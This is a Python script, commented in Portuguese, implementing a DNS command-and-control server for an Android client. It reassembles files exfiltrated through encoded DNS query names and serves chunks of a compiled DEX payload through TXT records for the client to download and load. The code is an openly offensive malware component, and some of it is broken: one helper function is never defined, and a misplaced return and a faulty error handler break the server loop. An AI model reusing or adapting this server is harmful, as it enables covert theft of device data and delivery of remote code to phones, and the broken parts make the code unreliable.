import java_compiler
import math
import socket
import struct
import base64

from dnslib import DNSRecord, DNSHeader, RR, TXT, QTYPE, A, AAAA, CNAME

# CONFIGURAÇÕES
SERVER_IP = "127.0.0.1"
PORT = 53
TARGET_DOMAIN = "malicious.test"  # O domínio sufixo que o app Android está buscando

sessions = {}

def decode_base32_dns_safe(encoded):
    """
    Decodifica string Base32 para bytes.
    Usa a biblioteca base64 padrão do Python.
    """
    import base64
    # Base32 requer padding, adiciona se necessário
    padding = len(encoded) % 8
    if padding:
        encoded += '=' * (8 - padding)
    # Converte para uppercase (Base32 padrão)
    encoded = encoded.upper()
    return base64.b32decode(encoded)

def parse_pluggable_header(header_part):
    """
    Decodifica o header ASCII das técnicas pluggáveis.
    Formato: s<sessionId>.q<seq>.t<total>
    Retorna: (session_id, seq, total)
    """
    tokens = header_part.split('.')
    if len(tokens) != 3:
        raise ValueError(f"Header inválido: {header_part}")

    session_id = tokens[0][1:]  # remove 's'
    seq = int(tokens[1][1:], 36)  # remove 'q', converte base36
    total = int(tokens[2][1:], 36)  # remove 't', converte base36

    return session_id, seq, total

def prepare_sequenced_chunks(image_data, max_payload_size=63):
    """
    Transforma a imagem em uma lista de 'Chunks Sequenciados'.
    Cada item da lista é: [Header Binário] + [Pedaço da Imagem]
    """
    # 1. Normalização: Garante que estamos lidando com bytes
    if isinstance(image_data, str):
        payload_bytes = image_data.encode('utf-8')
    else:
        payload_bytes = image_data

    # 2. Cálculo do tamanho real do payload (descontando o header de 4 bytes)
    header_size = 4  # 2 bytes (seq) + 2 bytes (total)
    chunk_body_size = max_payload_size - header_size

    total_len = len(payload_bytes)
    total_chunks_count = math.ceil(total_len / chunk_body_size)

    sequenced_chunks = []

    for seq_id in range(total_chunks_count):
        start = seq_id * chunk_body_size
        end = start + chunk_body_size

        chunk_body = payload_bytes[start:end]

        # Criação do Header Binário (!HH)
        # Sequence ID | Total Count
        header = struct.pack("!HH", seq_id, total_chunks_count)

        # Montagem do "Pacote Híbrido" (Binário + Dados)
        raw_chunk = header + chunk_body
        sequenced_chunks.append(raw_chunk)

    return sequenced_chunks


def get_image_as_base64_string(image_path):
    """Lê imagem do disco e retorna string Base64 limpa."""
    try:
        with open(image_path, "rb") as image_file:
            binary_data = image_file.read()
            return base64.b64encode(binary_data).decode('utf-8')
    except FileNotFoundError:
        print(f"[ERROR] Imagem {image_path} não encontrada.")
        return ""


def get_info_from_chunk(base64_received):
    raw_chunk = base64.urlsafe_b64decode(base64_received)

    seq_id, total = struct.unpack('!HH', raw_chunk[:4])
    #payload = base64.b64decode(raw_chunk[4:]).decode()
    payload = raw_chunk[4:].decode('utf-8')
    #print(f'seq_id: {seq_id}   | total: {total}   | payload: {payload}')
    return (seq_id, total, payload)


def save_file(session):
    filename = "exfiltrated_" + session['filename']
    chunks = session['chunks']
    expected = session['expected_chunks']

    with open(filename, "wb") as f:
        for i in range(expected):
            if i in chunks:
                f.write(chunks[i])
            else:
                print(f"[CRITICAL] Chunk {i} faltando no arquivo final!")
    print(f"[***] Arquivo salvo: {filename}")


def start_dns_server():

    java_compiler.create_files_dex()
    jar_bytes = open("classes.dex", "rb").read()
    chunk_repository = java_compiler.create_byte_chunks(jar_bytes, 45)
    print(f"{len(chunk_repository)} chunks created.")

    udp_socket = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    udp_socket.bind((SERVER_IP, PORT))
    print(f"[*] DNS Server C2 started in {SERVER_IP}:{PORT}")
    print(f"[*] Waiting for queries to *.{TARGET_DOMAIN}...\n")

    try:
        while True:
            try:
                # Recebe o pacote e o endereço do cliente
                data, addr = udp_socket.recvfrom(512)
                client_ip = addr[0]

                # Parse do pacote DNS
                request = DNSRecord.parse(data)
                qname = str(request.q.qname)
                qtype = QTYPE[request.q.qtype]

                reply = DNSRecord(DNSHeader(id=request.header.id, qr=1, aa=1, ra=1), q=request.q)

                # Filtra apenas queries para o domínio alvo
                if TARGET_DOMAIN not in qname:
                    return

                print("-" * 50)
                print(f"[+] Received query from {addr[0]}: {qname} ({qtype})")
                qname_parts = qname.split('.')
                if len(qname_parts) > 2:
                    print(f"    [DEBUG] QNAME parts count: {len(qname_parts)}")
                    print(f"    [DEBUG] First part: {qname_parts[0][:50]}...")
                    print(f"    [DEBUG] Last parts: {qname_parts[-3:]}")

                payload_enc = qname.split('.')[0]

                if qtype == "A":
                    try:
                        decoded_data = base64.urlsafe_b64decode(payload_enc).decode('utf-8')
                        if decoded_data.startswith("INIT:"):
                            # Formato: INIT:foto.jpg:2147483647
                            _, filename, total = decoded_data.split(":")
                            sessions[client_ip] = {
                                'chunks': {},
                                'filename': filename,
                                'expected_chunks': int(total)
                            }
                            print(f"[+] Sessão iniciada para {client_ip}: Recebendo {filename} ({total} chunks)")
                            reply.add_answer(RR(qname, QTYPE.A, rdata=A("127.0.0.1")))  # ACK INIT

                        elif decoded_data == "FINISH":
                            if client_ip in sessions:
                                save_file(sessions[client_ip])
                                del sessions[client_ip]
                                print(f"[+] Transferência finalizada com sucesso para {client_ip}")
                            reply.add_answer(RR(qname, QTYPE.A, rdata=A("127.0.0.2")))  # ACK FINISH

                        else:
                            print(f"[!] EXFILTRATED DATA (Decoded): {decoded_data}")
                            reply.add_answer(RR(qname, QTYPE.A, rdata=A("127.0.0.3")))  # ACK RECEIVED

                    except Exception as e:
                        print(f"[x] Falha ao decodificar payload: {e}")
                        reply.add_answer(RR(qname, QTYPE.A, rdata=A("127.255.255.255")))  # ERROR

                if qtype == "AAAA":
                    # Primeiro tenta formato legado (Base64 com header binário)
                    try:
                        raw_bytes = base64.urlsafe_b64decode(payload_enc)
                        # Verifica se é formato legado (deve ter pelo menos 8 bytes para header)
                        if len(raw_bytes) >= 8:
                            seq_id, total_chunks = struct.unpack("!ii", raw_bytes[:8])
                            image_data = raw_bytes[8:]

                            if client_ip in sessions:
                                sessions[client_ip]['chunks'][seq_id] = image_data
                                print(f"    [.] Chunk {seq_id}/{total_chunks} recebido de {client_ip} (LEGACY)")
                                reply.add_answer(RR(qname, QTYPE.AAAA, rdata=AAAA("::1")))
                            else:
                                print(f"[!] Chunk órfão recebido de {client_ip} (sem INIT) - LEGACY")
                        else:
                            raise ValueError("Payload muito pequeno para formato legado")

                    except Exception as e:
                        # Se falhar, tenta formato pluggável (Base32 com header ASCII)
                        try:
                            result = extract_payload_and_header_from_qname(qname)

                            if result:
                                payload_base32, header_part, session_id, seq, total = result

                                # Decodifica payload de Base32 para bytes
                                image_data = decode_base32_dns_safe(payload_base32)

                                # Cria session se não existir (para formato pluggável)
                                if client_ip not in sessions:
                                    sessions[client_ip] = {
                                        'chunks': {},
                                        'filename': f'pluggable_{session_id}',
                                        'expected_chunks': total
                                    }
                                    print(f"[+] Sessão iniciada (PLUGGABLE) para {client_ip}: {total} chunks")

                                # Verifica se o total bate
                                if sessions[client_ip]['expected_chunks'] != total:
                                    print(f"[!] AVISO: Total de chunks diferente na sessão!")
                                    sessions[client_ip]['expected_chunks'] = total

                                # Armazena o chunk
                                sessions[client_ip]['chunks'][seq] = image_data
                                print(f"    [.] Chunk {seq}/{total} recebido de {client_ip} (PLUGGABLE - técnica base32)")
                                reply.add_answer(RR(qname, QTYPE.AAAA, rdata=AAAA("::1")))
                            else:
                                print(f"[!] Falha ao decodificar payload (nem legado nem pluggável)")
                                print(f"[!] QNAME: {qname}")
                                print(f"[!] Erro: {e}")

                        except Exception as ex:
                            print(f"[x] Falha ao decodificar payload pluggável: {ex}")
                            print(f"[!] QNAME completo: {qname}")
                            print(f"[!] Payload enc: {payload_enc}")

                if qtype == "TXT":
                    try:
                        requested_index = int(qname.split('.')[0])
                        if 0 <= requested_index < len(chunk_repository):
                            raw_chunk_bytes = chunk_repository[requested_index]
                            b64_transport_payload = base64.urlsafe_b64encode(raw_chunk_bytes).decode('utf-8')
                            reply.add_answer(RR(qname, QTYPE.TXT, rdata=TXT(b64_transport_payload)))
                            print(f"[>] Chunk #{requested_index} enviado ({len(b64_transport_payload)} bytes)")
                        else:
                            reply.add_answer(RR(qname, QTYPE.TXT, rdata=TXT("ERROR_OUT_OF_BOUNDS")))
                            print(f"[!] Cliente pediu índice inválido: {requested_index}")
                    except ValueError:
                        # Cliente enviou texto no lugar de número (ex: 'auth.malicious.test')
                        # Pode ser um comando de controle, não pedido de imagem
                        print(f"[?] Query não-numérica recebida: {int(qname.split('.')[0])}")
                        reply.add_answer(RR(qname, QTYPE.TXT, rdata=TXT("CMD_ACK")))
                if qtype == "CNAME":
                    returned_name = "domain.true.com"
                    reply.add_answer(RR(qname, QTYPE.CNAME, rdata=CNAME(returned_name)))
                    print(f"[>] Nome enviado ao client: {returned_name}")

                # Envia a resposta de volta ao Android
                udp_socket.sendto(reply.pack(), addr)

            except Exception as e:
                print(f"[ERROR] Erro no loop principal: {e}")

    except PermissionError:
        print("[CRITICAL] Erro de permissão: A porta 53 requer root ou admin.")
    finally:
        udp_socket.close()

if __name__ == "__main__":
    start_dns_server()